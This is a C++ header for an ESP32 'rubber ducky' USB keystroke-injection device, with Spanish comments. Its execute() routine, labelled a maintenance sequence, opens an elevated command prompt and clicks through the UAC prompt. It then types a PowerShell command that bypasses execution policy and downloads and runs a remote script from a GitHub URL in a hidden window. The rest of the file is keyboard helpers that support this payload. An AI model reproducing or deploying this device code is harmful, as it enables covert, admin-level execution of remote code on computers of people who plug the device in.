/*
 * Ducky.h
 * Rubber ducky
 */

#pragma once

#include "USB.h"
#include "USBHIDKeyboard.h"
#include <stdint.h>

#include "StatusLed.h"

namespace Ducky {

    // =====================================================
    // CONFIGURACIÓN
    // =====================================================

    USBHIDKeyboard Keyboard;

    const unsigned long USB_START_DELAY = 3000;

    // =====================================================
    // FUNCIONES GENÉRICAS DE TECLADO
    // =====================================================

    // Inicializa el USB y el teclado HID.
    inline void keyboardInit() {
        USB.begin();
        Keyboard.begin();
        // Keyboard.begin(KeyboardLayout_es_ES);
    }

    // Envía una tecla al dispositivo conectado.
    inline void keyboardKey(uint8_t key) {
        Keyboard.write(key);
    }

    // Envía una cadena de texto con el teclado HID.
    inline void keyboardText(const char* text) {
        Keyboard.print(text);
    }

    // Envía la tecla Tab.
    inline void keyboardTab() {
        Keyboard.write(KEY_TAB);
    }

    // Envía la barra espaciadora.
    inline void keyboardSpace() {
        Keyboard.write(KEY_SPACE);
    }

    // Envía la flecha hacia arriba.
    inline void keyboardArrowUp() {
        Keyboard.write(KEY_UP_ARROW);
    }

    // Envía la flecha hacia abajo.
    inline void keyboardArrowDown() {
        Keyboard.write(KEY_DOWN_ARROW);
    }

    // Envía la flecha hacia la izquierda.
    inline void keyboardArrowLeft() {
        Keyboard.write(KEY_LEFT_ARROW);
    }

    // Envía la flecha hacia la derecha.
    inline void keyboardArrowRight() {
        Keyboard.write(KEY_RIGHT_ARROW);
    }

    // Suelta todas las teclas que estén presionadas.
    inline void keyboardRelease() {
        Keyboard.releaseAll();
    }

    // Comparte la lógica de presión y liberación de los atajos.
    inline void keyboardShortcutImpl(uint8_t key1, uint8_t key2, uint8_t key3) {
        Keyboard.press(key1);
        Keyboard.press(key2);

        if (key3 != 0) {
            Keyboard.press(key3);
        }

        delay(150);
        keyboardRelease();
    }

    // Presiona dos teclas simultáneamente y luego las suelta.
    inline void keyboardShortcut(uint8_t key1, uint8_t key2) {
        keyboardShortcutImpl(key1, key2, 0);
    }

    // Presiona tres teclas simultáneamente y luego las suelta.
    inline void keyboardShortcut(uint8_t key1, uint8_t key2, uint8_t key3) {
        keyboardShortcutImpl(key1, key2, key3);
    }

    // Presiona la tecla Windows junto con la tecla indicada.
    inline void keyboardWin(uint8_t key) {
        keyboardShortcut(KEY_LEFT_GUI, key);
    }

    // Convierte un dígito en la tecla correspondiente del teclado numérico HID.
    inline uint8_t keyboardNumpadKey(char digit) {
        switch (digit) {
            case '0':   return KEY_KP_0;
            case '1':   return KEY_KP_1;
            case '2':   return KEY_KP_2;
            case '3':   return KEY_KP_3;
            case '4':   return KEY_KP_4;
            case '5':   return KEY_KP_5;
            case '6':   return KEY_KP_6;
            case '7':   return KEY_KP_7;
            case '8':   return KEY_KP_8;
            case '9':   return KEY_KP_9;
            default:    return 0;
        }
    }

    // Envía un carácter usando Alt y su código decimal.
    inline void keyboardAltCode(char character) {
        uint8_t code = (uint8_t) character;

        char digits[4];
        snprintf(digits, sizeof(digits), "%u", code);

        Keyboard.press(KEY_LEFT_ALT);
        delay(10);

        for (uint8_t i = 0; digits[i] != '\0'; i++) {
            uint8_t key = keyboardNumpadKey(digits[i]);

            if (key == 0) {
                continue;
            }

            Keyboard.press(key);
            delay(5);
            Keyboard.release(key);
            delay(5);
        }

        Keyboard.release(KEY_LEFT_ALT);
        delay(10);
    }

    // Escribe texto carácter por carácter, usando códigos Alt cuando hace falta.
    inline void keyboardType(const char* text) {
        while (*text) {
            char c = *text++;

            if ((c >= 'a' && c <= 'z') ||
                (c >= 'A' && c <= 'Z') ||
                (c >= '0' && c <= '9')) {
                Keyboard.write(c);
            } else if (c == ' ') {
                Keyboard.write(KEY_SPACE);
            } else {
                keyboardAltCode(c);
            }
        }
    }

    // =====================================================
    // SECUENCIA DE MANTENIMIENTO
    // =====================================================

    // Ejecuta la secuencia de mantenimiento configurada.
    inline void execute() {
        StatusLed::setBlue();
        delay(USB_START_DELAY);
        StatusLed::setCyan();

        // Abrir Ejecutar (Windows + r)
        keyboardWin('r');
        delay(500);

        // Escribir CMD
        keyboardText("cmd");
        delay(50);

        // Solicitar CMD como administrador (Ctrl + Shift + Enter)
        keyboardShortcut(KEY_LEFT_CTRL, KEY_LEFT_SHIFT, KEY_RETURN);
        delay(1000);

        keyboardArrowLeft();
        keyboardKey(KEY_RETURN);
        delay(2000);

        keyboardType(
            //"powershell -NoProfile -Command \"Start-Process powershell -ArgumentList '-NoExit','-Command','Set-ExecutionPolicy Bypass -Scope Process -Force; irm https://raw.githubusercontent.com/jesusbmx/ESP32_Ducky/refs/heads/master/Ps.ps1 | iex' -WindowStyle Hidden\" & exit"
            "powershell -NoProfile -Command \"Start-Process powershell -ArgumentList '-NoExit','-Command','Set-ExecutionPolicy Bypass -Scope Process -Force; irm https://raw.githubusercontent.com/jesusbmx/ESP32_Ducky/refs/heads/master/Ps.ps1 | iex' -WindowStyle Hidden\""
        );
        keyboardKey(KEY_RETURN);
        delay(500);

        StatusLed::setGreen();
    }
}